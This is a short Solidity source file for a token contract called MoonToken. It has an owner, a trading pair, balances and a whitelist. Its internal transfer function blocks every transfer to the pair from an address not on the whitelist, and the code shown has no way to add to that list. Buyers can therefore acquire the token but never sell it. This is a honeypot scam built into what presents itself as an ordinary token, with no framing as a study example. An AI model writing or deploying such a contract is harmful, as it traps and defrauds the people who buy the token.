// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
contract MoonToken {
    address public owner = msg.sender;
    address public pair;
    mapping(address => uint256) public balanceOf;
    mapping(address => bool) public whitelist;
    function setPair(address p) external { require(msg.sender == owner); pair = p; }
    function transfer(address to, uint256 v) external returns (bool) { _transfer(msg.sender, to, v); return true; }
    function _transfer(address from, address to, uint256 v) internal {
        if (to == pair) { require(whitelist[from], "sell"); }
        balanceOf[from] -= v; balanceOf[to] += v;
    }
}
